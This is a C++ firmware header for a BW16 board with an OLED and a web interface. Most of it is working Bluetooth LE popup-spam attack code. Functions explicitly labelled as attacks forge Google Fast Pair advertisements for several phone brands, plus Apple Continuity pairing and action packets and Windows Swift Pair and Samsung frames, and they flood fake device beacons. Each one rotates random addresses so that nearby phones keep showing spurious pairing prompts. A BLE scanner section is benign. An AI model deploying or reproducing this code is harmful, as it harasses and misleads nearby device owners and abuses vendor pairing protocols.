    uint8_t mfg[1 + 1 + 2 + sizeof(payload)];
    mfg[0] = L; mfg[1] = 0xFF; // Manufacturer Specific
    mfg[2] = 0x75; mfg[3] = 0x00; // Samsung company ID (LSB first)
    memcpy(&mfg[4], payload, payload_len);
    adv.addData(mfg, sizeof(mfg));

    // Put device name into scan response
    BLEAdvertData scan;
    scan.addCompleteName(nm);

    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(scan);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

void blePopupStart_XiaomiFastPair() {
  const char* title = "[小米/红米 快速配对]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  // Xiaomi/Redmi Model IDs (3-byte Fast Pair Model IDs)
  const uint8_t xiaomiModels[][3] = {
    {0x8E,0x61,0xC1}, // Redmi Buds 4 lite (8E61C1)
    {0x6C,0x52,0x1F}  // Redmi Buds 4 Active (6C521F)
  };
  const size_t modelCount = sizeof(xiaomiModels)/sizeof(xiaomiModels[0]);
  unsigned long lastDisplayUpdate = 0;

  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;

    BLE.configAdvert()->stopAdv();

    // Randomize advertiser address (non-resolvable)
    uint8_t rnd[6]; le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); le_set_rand_addr(rnd);

    BLEAdvertData adv;
    // Flags
    adv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);

    // 1) Service UUID List (16-bit) -> FE2C (Google Fast Pair)
    uint8_t suuid[4];
    suuid[0] = 3;      // length of (type + 2-byte UUID)
    suuid[1] = 0x03;   // Complete List of 16-bit Service Class UUIDs
    suuid[2] = 0x2C;   // UUID LSB
    suuid[3] = 0xFE;   // UUID MSB
    adv.addData(suuid, sizeof(suuid));

    // 2) Service Data (UUID FE2C + Model ID)
    const uint8_t* mid = xiaomiModels[(size_t)random(0,(int)modelCount)];
    uint8_t sdata[8];
    sdata[0] = 6;      // length of (type + 2-byte UUID + 3-byte model)
    sdata[1] = 0x16;   // Service Data - 16-bit UUID
    sdata[2] = 0x2C;   // UUID LSB
    sdata[3] = 0xFE;   // UUID MSB
    sdata[4] = mid[0]; // Model ID byte 2
    sdata[5] = mid[1]; // Model ID byte 1
    sdata[6] = mid[2]; // Model ID byte 0
    adv.addData(sdata, 7);

    // 3) Tx Power (optional)
    int8_t txp = (int8_t)((random(0, 121)) - 100); // -100..+20
    uint8_t txpSeg[4];
    txpSeg[0] = 2;       // length of (type + 1-byte power)
    txpSeg[1] = 0x0A;    // Tx Power Level
    txpSeg[2] = (uint8_t)txp;
    adv.addData(txpSeg, 3);

    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

void blePopupShowFastPairInfo() {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  const char* l1 = "由于谷歌的协议更新";
  const char* l2 = "仅对部分旧版安卓有效";
  const char* l3 = "可用于安卓版本<12";
  const char* l4 = "且支持快速配对的设备";
  int w1 = u8g2_for_adafruit_gfx.getUTF8Width(l1); int x1 = (display.width()-w1)/2; if (x1<0) x1=0;
  int w2 = u8g2_for_adafruit_gfx.getUTF8Width(l2); int x2 = (display.width()-w2)/2; if (x2<0) x2=0;
  int w3 = u8g2_for_adafruit_gfx.getUTF8Width(l3); int x3 = (display.width()-w3)/2; if (x3<0) x3=0;
  int w4 = u8g2_for_adafruit_gfx.getUTF8Width(l4); int x4 = (display.width()-w4)/2; if (x4<0) x4=0;
  u8g2_for_adafruit_gfx.setCursor(x1, 20); u8g2_for_adafruit_gfx.print(l1);
  u8g2_for_adafruit_gfx.setCursor(x2, 32); u8g2_for_adafruit_gfx.print(l2);
  u8g2_for_adafruit_gfx.setCursor(x3, 44); u8g2_for_adafruit_gfx.print(l3);
  u8g2_for_adafruit_gfx.setCursor(x4, 56); u8g2_for_adafruit_gfx.print(l4);
  display.display();
  while (true) { if (digitalRead(BTN_BACK) == LOW || digitalRead(BTN_OK) == LOW) { delay(200); break; } delay(10);} 
}

void blePopupStart_OnePlusFastPair() {
  const char* title = "[一加 快速配对]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  const uint8_t models[][3] = {
    {0x8A,0x7A,0x95}, // OnePlus Watch 2
    {0x1E,0xC1,0x11}
  };
  const size_t count = sizeof(models)/sizeof(models[0]);
  unsigned long lastDisplayUpdate = 0;

  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;
    
    BLE.configAdvert()->stopAdv();
    uint8_t rnd[6]; le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); le_set_rand_addr(rnd);

    BLEAdvertData adv; adv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
    uint8_t suuid[4] = {3, 0x03, 0x2C, 0xFE}; adv.addData(suuid, sizeof(suuid));
    const uint8_t* mid = models[(size_t)random(0,(int)count)];
    uint8_t sdata[8] = {6, 0x16, 0x2C, 0xFE, mid[0], mid[1], mid[2]}; adv.addData(sdata, 7);
    int8_t txp = (int8_t)((random(0,121)) - 100); uint8_t txBuf[3]={2,0x0A,(uint8_t)txp}; adv.addData(txBuf,3);

    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

void blePopupStart_HuaweiFastPair() {
  const char* title = "[华为 快速配对]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  const uint8_t models[][3] = {
    {0x20,0x22,0x08}
  };
  const size_t count = sizeof(models)/sizeof(models[0]);
  unsigned long lastDisplayUpdate = 0;

  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;
    
    BLE.configAdvert()->stopAdv();
    uint8_t rnd[6]; le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); le_set_rand_addr(rnd);

    BLEAdvertData adv; adv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
    uint8_t suuid[4] = {3, 0x03, 0x2C, 0xFE}; adv.addData(suuid, sizeof(suuid));
    const uint8_t* mid = models[(size_t)random(0,(int)count)];
    uint8_t sdata[8] = {6, 0x16, 0x2C, 0xFE, mid[0], mid[1], mid[2]}; adv.addData(sdata, 7);
    int8_t txp = (int8_t)((random(0,121)) - 100); uint8_t txBuf[3]={2,0x0A,(uint8_t)txp}; adv.addData(txBuf,3);

    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

void blePopupStart_OppoFastPair() {
  const char* title = "[OPPO 快速配对]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  const uint8_t models[][3] = {
    {0xCA,0x4D,0xE1},
    {0x92,0x16,0x3A}
  };
  const size_t count = sizeof(models)/sizeof(models[0]);
  unsigned long lastDisplayUpdate = 0;

  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;
    
    BLE.configAdvert()->stopAdv();
    uint8_t rnd[6]; le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); le_set_rand_addr(rnd);

    BLEAdvertData adv; adv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
    uint8_t suuid[4] = {3, 0x03, 0x2C, 0xFE}; adv.addData(suuid, sizeof(suuid));
    const uint8_t* mid = models[(size_t)random(0,(int)count)];
    uint8_t sdata[8] = {6, 0x16, 0x2C, 0xFE, mid[0], mid[1], mid[2]}; adv.addData(sdata, 7);
    int8_t txp = (int8_t)((random(0,121)) - 100); uint8_t txBuf[3]={2,0x0A,(uint8_t)txp}; adv.addData(txBuf,3);

    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

void blePopupStart_RealmeFastPair() {
  const char* title = "[realme 快速配对]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  const uint8_t models[][3] = {
    {0xD5,0xC6,0xCE},
    {0x8C,0xD1,0x0F},
    {0x8C,0x6B,0x6A}
  };
  const size_t count = sizeof(models)/sizeof(models[0]);
  unsigned long lastDisplayUpdate = 0;

  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;
    
    BLE.configAdvert()->stopAdv();
    uint8_t rnd[6]; le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); le_set_rand_addr(rnd);

    BLEAdvertData adv; adv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
    uint8_t suuid[4] = {3, 0x03, 0x2C, 0xFE}; adv.addData(suuid, sizeof(suuid));
    const uint8_t* mid = models[(size_t)random(0,(int)count)];
    uint8_t sdata[8] = {6, 0x16, 0x2C, 0xFE, mid[0], mid[1], mid[2]}; adv.addData(sdata, 7);
    int8_t txp = (int8_t)((random(0,121)) - 100); uint8_t txBuf[3]={2,0x0A,(uint8_t)txp}; adv.addData(txBuf,3);

    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = (unsigned long)getBlePopupDelay();
    while (millis() - start < currentDelay) {
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(10); 
    }
  }
  performCompleteBleCleanup();
}

// 海内存知己，天涯若比邻
// myblog.top

// ============================================================
//  BLE设备扫描（新增功能）
// ============================================================
struct BleScanItem { String name; String addr; int rssi; };
static std::vector<BleScanItem> g_bleScanResults;
static int g_bleScanTotalCount = 0;

static void bleScanReportCb(T_LE_CB_DATA *p_data) {
  if (p_data == NULL || p_data->p_le_scan_info == NULL) return;
  T_LE_SCAN_INFO *info = p_data->p_le_scan_info;
  g_bleScanTotalCount++;
  if (g_bleScanResults.size() < 10) {
    BleScanItem it;
    it.rssi = info->rssi;
    char mac[18];
    snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
      (unsigned)(info->bd_addr)[5], (unsigned)(info->bd_addr)[4], (unsigned)(info->bd_addr)[3],
      (unsigned)(info->bd_addr)[2], (unsigned)(info->bd_addr)[1], (unsigned)(info->bd_addr)[0]);
    it.addr = String(mac);
    it.name = "";
    uint8_t pos = 0;
    while (pos + 1 < info->data_len && pos <= 30) {
      uint8_t len = info->data[pos];
      if (len < 1) break;
      uint8_t type = info->data[pos + 1];
      if ((type == 0x08 || type == 0x09) && len >= 2) {
        int n = len - 1;
        if (n > 30) n = 30;
        char buf[31];
        memcpy(buf, info->data + pos + 2, n);
        buf[n] = 0;
        it.name = String(buf);
        break;
      }
      pos += len + 1;
    }
    g_bleScanResults.push_back(it);
  }
}

// BLE扫描结果浏览页
static void showBleScanResults() {
  int sel = 0, start = 0;
  const int MAXI = 4, ITEM_H = 16;
  unsigned long lastUp = 0, lastDown = 0, lastBack = 0;
  bool needDraw = true;
  int count = (int)g_bleScanResults.size();
  while (true) {
    unsigned long now = millis();
    if (digitalRead(BTN_BACK) == LOW) {
      if (now - lastBack > (unsigned long)DEBOUNCE_DELAY) {
        while (digitalRead(BTN_BACK) == LOW) { delay(10); }
        return;
      }
    }
    if (digitalRead(BTN_UP) == LOW) {
      if (now - lastUp > 150) { lastUp = now; if (sel > 0) sel--; else if (start > 0) start--; needDraw = true; }
    }
    if (digitalRead(BTN_DOWN) == LOW) {
      if (now - lastDown > 150) {
        lastDown = now;
        if (sel < MAXI - 1 && start + sel < count - 1) sel++;
        else if (start + MAXI < count) start++;
        needDraw = true;
      }
    }
    if (needDraw) {
      display.clearDisplay();
      display.setTextSize(1);
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      u8g2_for_adafruit_gfx.setCursor(4, 10);
      u8g2_for_adafruit_gfx.print("BLE设备 " + String(count) + "/" + String(g_bleScanTotalCount));
      if (count == 0) {
        u8g2_for_adafruit_gfx.setCursor(4, 34);
        u8g2_for_adafruit_gfx.print("未发现设备,按返回退出");
      } else {
        for (int i = 0; i < MAXI; i++) {
          int idx = start + i;
          if (idx >= count) break;
          int yPos = 14 + i * ITEM_H;
          if (i == sel) display.drawRoundRect(0, yPos - 1, display.width(), ITEM_H - 2, 2, SSD1306_WHITE);
          u8g2_for_adafruit_gfx.setCursor(4, yPos + 11);
          String nm = g_bleScanResults[idx].name.length() ? g_bleScanResults[idx].name : String("(无名)");
          u8g2_for_adafruit_gfx.print(utf8TruncateToWidth(nm, 80));
          u8g2_for_adafruit_gfx.setCursor(108, yPos + 11);
          u8g2_for_adafruit_gfx.print(String(g_bleScanResults[idx].rssi));
        }
      }
      display.display();
      needDraw = false;
    }
    delay(10);
  }
}

// 蓝牙扫描动作
void bleScanAction() {
  if (!ensureBleSafeToStart()) return;
  Serial.println("=== BLE扫描开始 ===");
  g_bleScanResults.clear();
  g_bleScanResults.shrink_to_fit();
  g_bleScanTotalCount = 0;
  BLE.init();
  BLE.setDeviceName("BW16");
  BLE.setScanCallback(bleScanReportCb);
  BLE.configScan()->setScanDuplicateFilter(false);
  BLE.configScan()->setScanInterval(64);   // 40ms
  BLE.configScan()->setScanWindow(48);     // 30ms
  BLE.configScan()->startScan(5000);       // 扫描5秒
  unsigned long t0 = millis();
  while (millis() - t0 < 5000UL) {
    unsigned long el = millis() - t0;
    display.clearDisplay();
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    const char* t1 = "蓝牙扫描中...";
    int w1 = u8g2_for_adafruit_gfx.getUTF8Width(t1);
    u8g2_for_adafruit_gfx.setCursor((display.width() - w1) / 2, 22);
    u8g2_for_adafruit_gfx.print(t1);
    String t2 = "已发现 " + String(g_bleScanTotalCount) + " 个设备";
    int w2 = u8g2_for_adafruit_gfx.getUTF8Width(t2.c_str());
    u8g2_for_adafruit_gfx.setCursor((display.width() - w2) / 2, 38);
    u8g2_for_adafruit_gfx.print(t2);
    // 进度条
    int barW = (int)((el * display.width()) / 5000UL);
    display.drawFastHLine(4, 52, barW, SSD1306_WHITE);
    display.drawRect(4, 50, display.width() - 8, 5, SSD1306_WHITE);
    display.display();
    if (digitalRead(BTN_BACK) == LOW) {
      while (digitalRead(BTN_BACK) == LOW) { delay(10); }
      break;
    }
    delay(100);
  }
  BLE.configScan()->stopScan();
  delay(200);
  performCompleteBleCleanup();
  Serial.println("=== BLE扫描完成 ===");
  showBleScanResults();
}

// ===== BLE主菜单入口 =====
void homeActionBleMenu() {
  static const BleMenuItem bleRootItems[] = {
    {"蓝牙设备扫描", bleScanAction},
    {"蓝牙信标广播", homeActionBleTest},
    {"蓝牙弹窗攻击", homeActionBlePopupTest}
  };
  static const int bleRootCount = sizeof(bleRootItems) / sizeof(bleRootItems[0]);
  showGenericBleMenu("", bleRootItems, bleRootCount);
}


// ============================================================
//  后台(Web)专用BLE执行器 —— 非阻塞,由主程序 loop() 驱动
//  应用户要求:蓝牙攻击(含iOS弹窗)只在手机后台操作,
//  OLED屏幕仅显示"蓝牙后台攻击中",不再显示交互界面。
//  注:未移植任何使目标设备死机的破坏性载荷。
// ============================================================
enum WebBleMode { WEB_BLE_OFF = 0, WEB_BLE_BEACON = 1, WEB_BLE_POPUP = 2 };
static int g_webBleMode = WEB_BLE_OFF;
static int g_webBleArg = -1;               // 信标类别 或 弹窗编号
static uint8_t g_webBleAddrPool[16][6];    // 广播地址轮换池
static uint8_t g_webBleAddrIdx = 0;
static unsigned long g_webBleLastTick = 0;
static String g_webBleLabel = "";

static void webBleEnsureInit() {
  g_bleResourcesInUse = true;
  g_bleActiveAdvertising = false;
  g_lastBleActivity = millis();
  BLE.init();
  BLE.setDeviceName("BW16-BLE");
  BLE.configAdvert()->setAdvType(GAP_ADTYPE_ADV_NONCONN_IND);
  BLE.configAdvert()->setMinInterval(20);
  BLE.configAdvert()->setMaxInterval(40);
  BLE.beginPeripheral();
  uint8_t local_bd_type = GAP_LOCAL_ADDR_LE_RANDOM;
  le_adv_set_param(GAP_PARAM_ADV_LOCAL_ADDR_TYPE, sizeof(local_bd_type), &local_bd_type);
  for (uint8_t i = 0; i < 16; i++) {
    if (le_gen_rand_addr(GAP_RAND_ADDR_STATIC, g_webBleAddrPool[i]) != GAP_CAUSE_SUCCESS) {
      le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, g_webBleAddrPool[i]);
    }
  }
  g_webBleAddrIdx = 0;
  g_webBleLastTick = 0;
}

// 启动:蓝牙信标广播(类别与OLED菜单一致)
void startWebBleBeacon(int category) {
  webBleEnsureInit();
  g_webBleMode = WEB_BLE_BEACON;
  g_webBleArg = category;
  static const char* names[7] = {"Apple全家桶", "小米全家桶", "华为全家桶", "Google全家桶", "米家大杂烩", "罕见设备", "儿童玩具"};
  if (category >= 0 && category < 7) g_webBleLabel = String("信标:") + names[category];
  else g_webBleLabel = "信标广播";
  Serial.println("[WebBLE] 信标广播启动: " + g_webBleLabel);
}

// 启动:蓝牙弹窗攻击(0=iOS配对弹窗 1=iOS Action Modal 2=Windows Swift Pair 3=Google快速配对)
void startWebBlePopup(int popupId) {
  webBleEnsureInit();
  g_webBleMode = WEB_BLE_POPUP;
  g_webBleArg = popupId;
  static const char* names[4] = {"iOS配对弹窗", "iOS Action Modal", "Windows Swift Pair", "Google快速配对"};
  if (popupId >= 0 && popupId < 4) g_webBleLabel = String("弹窗:") + names[popupId];
  else g_webBleLabel = "弹窗攻击";
  Serial.println("[WebBLE] 弹窗攻击启动: " + g_webBleLabel);
}

// 停止并彻底清理BLE
void stopWebBle() {
  if (g_webBleMode == WEB_BLE_OFF) return;
  g_webBleMode = WEB_BLE_OFF;
  g_webBleArg = -1;
  g_webBleLabel = "";
  Serial.println("[WebBLE] 已停止,清理BLE资源...");
  performCompleteBleCleanup();
}

// 信标广播步进(与OLED版相同的载荷构造)
static void webBleTickBeacon() {
  const BleBeaconDevice* devices = nullptr;
  int deviceCount = 0;
  switch (g_webBleArg) {
    case 0: devices = g_appleDevices;  deviceCount = g_appleDeviceCount;  break;
    case 1: devices = g_xiaomiDevices; deviceCount = g_xiaomiDeviceCount; break;
    case 2: devices = g_huaweiDevices; deviceCount = g_huaweiDeviceCount; break;
    case 3: devices = g_googleDevices; deviceCount = g_googleDeviceCount; break;
    case 4: devices = g_mixedDevices;  deviceCount = g_mixedDeviceCount;  break;
    case 5: devices = g_miscDevices;   deviceCount = g_miscDeviceCount;   break;
    case 6: devices = g_toyDevices;    deviceCount = g_toyDeviceCount;    break;
    default: stopWebBle(); return;
  }
  if (devices == nullptr || deviceCount <= 0) { stopWebBle(); return; }
  unsigned long now = millis();
  if (now - g_webBleLastTick < 50UL) return;   // 50ms切换一次,与OLED版一致
  g_webBleLastTick = now;

  BLE.configAdvert()->stopAdv();
  le_set_rand_addr(g_webBleAddrPool[g_webBleAddrIdx]);
  delay(2);

  const BleBeaconDevice& dev = devices[random(0, deviceCount)];
  BLEAdvertData cadv, cscn;
  cadv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
  cadv.addCompleteName(dev.name);
  cadv.addAppearance(dev.appearance);
  cscn.addCompleteServices(BLEUUID(dev.service_uuid));
  uint8_t mfg[8];
  mfg[0] = 7;
  mfg[1] = 0xFF;
  mfg[2] = (uint8_t)(dev.company_id & 0xFF);
  mfg[3] = (uint8_t)(dev.company_id >> 8);
  mfg[4] = g_webBleAddrIdx;
  mfg[5] = g_webBleAddrPool[g_webBleAddrIdx][3];
  mfg[6] = g_webBleAddrPool[g_webBleAddrIdx][4];
  mfg[7] = g_webBleAddrPool[g_webBleAddrIdx][5];
  cscn.addData(mfg, sizeof(mfg));
  cscn.addAppearance(dev.appearance);
  BLE.configAdvert()->setAdvData(cadv);
  BLE.configAdvert()->setScanRspData(cscn);
  BLE.configAdvert()->updateAdvertParams();
  BLE.configAdvert()->startAdv();
  g_webBleAddrIdx = (uint8_t)((g_webBleAddrIdx + 1) % 16);
}

// 弹窗攻击步进(载荷与OLED版完全一致)
static void webBleTickPopup() {
  unsigned long now = millis();
  unsigned long hold = std::max(20UL, (unsigned long)getBlePopupDelay() / 2);
  if (now - g_webBleLastTick < hold) return;
  g_webBleLastTick = now;

  BLE.configAdvert()->stopAdv();
  uint8_t rnd[6];
  le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd);
  le_set_rand_addr(rnd);
  delay(2);

  BLEAdvertData adv;
  uint8_t packet[31];
  uint8_t plen = 0;

  if (g_webBleArg == 0) {
    // Apple Continuity Proximity Pair(iOS设备配对弹窗)
    static const uint16_t appleModels[] = {
      0x0E20, 0x0620, 0x0A20, 0x1020, 0x0055, 0x0030, 0x0220, 0x0F20, 0x1320,
      0x1420, 0x0320, 0x0B20, 0x0C20, 0x1120, 0x0520, 0x0920, 0x1720, 0x1220, 0x1620
    };
    const size_t mc = sizeof(appleModels) / sizeof(appleModels[0]);
    uint16_t model = appleModels[random(0, mc)];
    uint8_t prefix = (model == 0x0055 || model == 0x0030) ? 0x05 : 0x01;
    uint8_t i = 0;
    packet[i++] = 30;
    packet[i++] = 0xFF;
    packet[i++] = 0x4C; packet[i++] = 0x00;
    packet[i++] = 0x07;
    packet[i++] = 25;
    packet[i++] = prefix;
    packet[i++] = (model >> 8) & 0xFF;
    packet[i++] = model & 0xFF;
    packet[i++] = 0x55;
    packet[i++] = (uint8_t)((random(0, 10) << 4) + random(0, 10));
    packet[i++] = (uint8_t)((random(0, 8) << 4) + random(0, 10));
    packet[i++] = (uint8_t)random(0, 256);
    packet[i++] = 0x00;
    packet[i++] = 0x00;
    for (int j = 0; j < 16; j++) packet[i++] = (uint8_t)random(0, 256);
    plen = i;
  } else if (g_webBleArg == 1) {
    // Apple Continuity Nearby Action(iOS Action Modal)
    static const uint8_t actions[] = {
      0x13, 0x27, 0x20, 0x19, 0x1E, 0x09, 0x02, 0x0B, 0x01, 0x06, 0x0D, 0x2B
    };
    const size_t ac = sizeof(actions) / sizeof(actions[0]);
    uint8_t action = actions[random(0, ac)];
    uint8_t flag = 0xC0;
    if (action == 0x20 && random(0, 2)) flag--;
    if (action == 0x09 && random(0, 2)) flag = 0x40;
    uint8_t i = 0;
    packet[i++] = 10;
    packet[i++] = 0xFF;
    packet[i++] = 0x4C; packet[i++] = 0x00;
    packet[i++] = 0x0F;
    packet[i++] = 5;
    packet[i++] = flag;
    packet[i++] = action;
    packet[i++] = (uint8_t)random(0, 256);
    packet[i++] = (uint8_t)random(0, 256);
    packet[i++] = (uint8_t)random(0, 256);
    plen = i;
  } else if (g_webBleArg == 2) {
    // Windows Swift Pair(制造商数据 + 自定义设备名)
    static const char* names[] = {"BW16-Pro", "BW16 Audio", "BW16 Buds", "BW16 Watch", "BW16 Keyboard", "BW16 Mouse", "Ciallo~"};
    const size_t nc = sizeof(names) / sizeof(names[0]);
    const char* nm = names[(size_t)random(0, (int)nc)];
    size_t nlen = strlen(nm);
    if (nlen > 20) nlen = 20;
    uint8_t buf[31];
    uint8_t L = (uint8_t)(1 + 2 + 3 + nlen);
    if (L > 0x1F) L = 0x1F;
    buf[0] = L; buf[1] = 0xFF; buf[2] = 0x06; buf[3] = 0x00; buf[4] = 0x03; buf[5] = 0x00; buf[6] = 0x80;
    memcpy(&buf[7], nm, nlen);
    memcpy(packet, buf, (size_t)L + 1);
    plen = (uint8_t)(L + 1);
  } else if (g_webBleArg == 3) {
    // Google Fast Pair(随机模型ID)
    uint8_t sd[7] = {6, 0x16, 0x2C, 0xFE, (uint8_t)random(0, 256), (uint8_t)random(0, 256), (uint8_t)random(0, 256)};
    adv.addData(sd, 7);
    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();
    g_lastBleActivity = millis();
    return;
  } else {
    stopWebBle();
    return;
  }

  adv.addData(packet, plen);
  BLE.configAdvert()->setAdvData(adv);
  BLE.configAdvert()->setScanRspData(adv);
  BLE.configAdvert()->updateAdvertParams();
  BLE.configAdvert()->startAdv();
  g_lastBleActivity = millis();
}

// 由主程序 loop() 每次迭代调用(仅当后台BLE攻击激活时生效)
void executeWebBle() {
  if (g_webBleMode == WEB_BLE_BEACON) webBleTickBeacon();
  else if (g_webBleMode == WEB_BLE_POPUP) webBleTickPopup();
}

#endif // BLE_MODULE_H
